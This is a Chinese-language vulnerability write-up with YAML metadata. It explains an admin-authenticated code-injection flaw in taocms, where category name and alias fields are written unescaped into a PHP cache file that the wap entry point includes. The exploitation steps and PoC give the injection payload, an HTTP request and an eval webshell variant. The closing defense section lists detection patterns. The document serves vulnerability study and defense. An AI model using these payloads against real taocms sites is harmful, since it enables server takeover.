---
id: web-php-taocms-category-cache-array-include-getshell
title: taocms 栏目缓存 getshell：栏目别名入库后原样拼进 cat_array.inc，wap 页面 include 触发代码执行
type: scenario
domain: web
path: web/php/rce
technique: taocms-category-cache-file-include-rce
aliases:
- taocms 缓存文件 getshell
- cat_array.inc
- createcache
- 栏目别名注入
- 缓存包含 getshell
tags:
- php
- taocms
- cache-file
- code-injection
- include
- webshell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V779
  verified_at: '2026-11-14T19:36:22+08:00'
  notes: 已对照 createcache 代码、栏目编辑表单、cat_array.inc 内容与 /wap/ 触发 phpinfo 截图核对，payload 原样进入 PHP 数组缓存并经 include 执行与原文一致。未验证点：原文栏目名称/别名与缓存 name 字段的对应截图自身不完全一致；未实际复现；外链图缺失；无 sources/source_url。
---

## 一句话结论

taocms 生成栏目缓存时，把数据库 `cms_category` 表中的栏目名/别名直接拼进 `<?php $cats=array(...); ?>` 并写入 `cache/cat_array.inc`，而 `wap/index.php` 等入口直接 `include` 该文件；管理员在「管理栏目」把别名设为 `');phpinfo();/*` 之类的 payload 并生成缓存，即可让缓存的 PHP 文件执行任意代码。

## 原理

- **数据流**：`include/Model/Category.php` 的 `createcache()` 用 `getlist(TB.'category')` 取出栏目记录，然后字符串拼接：
  `$arrayData .= $cat['id'].'=>array(\r\n'name'=>'".$cat['name'].",\r\n'nickname'=>"'.$cat['nickname'].",...`
  最后 `file_put_contents(SYS_ROOT.CACHE.'cat_array.inc', $arrayData)`。
- **过滤为何无效**：栏目数据经 `columsdata()` 取自 `$_POST`，`add_one()` 插入时虽然调用了 `safeword()`，但缓存文件是把数据库值原样拼进 PHP 数组字面量——转义上下文（SQL 插入）与执行上下文（PHP 源码）不同，`safeword` 的双写/反斜杠处理不能保证 PHP 语法安全。
- **拼接逃逸**：payload `');phpinfo();/*` 使数组元素变成 `'name' => '');phpinfo();/*`：`''` 是空字符串，`)` 关闭外层 `array(`，`;phpinfo();` 作为独立语句执行，`/*` 注释掉后面的数组元素与收尾，文件仍是合法 PHP。
- **触发点**：`wap/index.php` 中 `include(SYS_ROOT.CACHE.'cat_array.inc')`；`Cms.php`、`Spider.php`、`install.php` 等也有 include 或写缓存的引用。缓存文件生成后，请求 `/wap/` 即执行。
- **为什么成立**：缓存机制把数据库内容当作代码模板的一部分；数据库内容受后台表单控制，而缓存文件被 PHP 直接 include，等价于把用户输入当代码执行。缓存文件是否可写只影响生成方式，不改变“数据→代码”的本质。

## 触发条件

- 已登录后台管理员会话，能「添加/编辑栏目」（提交 `name`/`nickname` 等字段）。
- 能触发「生成栏目缓存」（`action=category&ctrl=createcache`），或缓存文件不可写时由 `Cms::lists()` 回退到数据库查询（此时需让缓存可写才能利用）。
- `cache/cat_array.inc` 对 Web 进程可写；站点存在 include 该缓存的入口（默认 `wap/index.php`）。

## 利用步骤

1. 登录后台，进入「管理栏目」新增或编辑栏目，在「栏目别名/栏目名称」填入 payload：`');phpinfo();/*`。
2. 保存栏目后点击「生成栏目缓存」，或访问会触发 `createcache()` 的入口。
3. 查看 `cache/cat_array.inc`，确认 payload 已原样进入 PHP 数组字面量。
4. 访问 `http://target/wap/`（include 点），若看到 `phpinfo()` 输出即代码执行；将 payload 换成 `');@eval($_REQUEST[cmd]);/*` 可做 webshell。
5. 清理缓存文件中的 payload 或重新生成正常缓存。

## PoC

后台提交（示意）：

```http
POST /admin/admin.php?action=category&ctrl=add HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
Content-Type: application/x-www-form-urlencoded

name=日记&nickname=%27%29%3Bphpinfo%28%29%3B%2F%2A&...
```

生成的 `cache/cat_array.inc`（原文截图）：

```php
<?php
$cats=array(
0=>array('name'=>'未分组','status'=>0,'orders'=>0,'id'=>0),
2=>array('name'=>'');phpinfo();/*,
'nickename'=>'',
'id'=>'2',
...
?>
```

访问 `http://target/wap/` 触发 include 执行。

## 变体与关联

- **变体**：栏目名称、描述、模板字段等所有进入缓存的数据库字段都可作为注入点；`art_array.inc` 等其它缓存文件同理。
- **变体**：缓存文件路径若可预测且可被直接访问，也可直接请求该 `.inc`（若 Web 配置解析 .inc）；否则需借助 include 入口。
- **关联**：[[web-php-taocms-config-write-safeword-quote-escape-getshell]]（同系统 config.php 写入 getshell）、[[web-php-rce-install-config-unescaped-dbname]]（安装向导写 config 的同类链）、[[web-php-rce-dedecms-homepageset-task-do-stored-file-write]]（后台存储数据写入 PHP 文件的同类链）。
- **边界**：缓存目录不可写时 `Cms::lists()` 会回退直接查库，缓存不会生成；`safeword` 若改为正确的 `var_export`/序列化写缓存则失效。

## 检测与防御

- **防御**：缓存文件使用 `var_export($array, true)` 生成（自动转义引号），不要手工字符串拼接；缓存目录放在 Web 根之外，或禁止直接访问与 include 不可信缓存。
- **加固**：后台栏目字段做字符白名单；缓存文件权限最小化；定期清理/重建缓存。
- **检测**：`cache/*.inc` 内容出现 `phpinfo`/`eval`/`assert`/`$_REQUEST` 等特征；后台提交的栏目名含 `');`、`/*`、`*/`；访问 `/wap/` 等入口后出现异常 PHP 输出；缓存文件修改时间与栏目编辑操作对应。
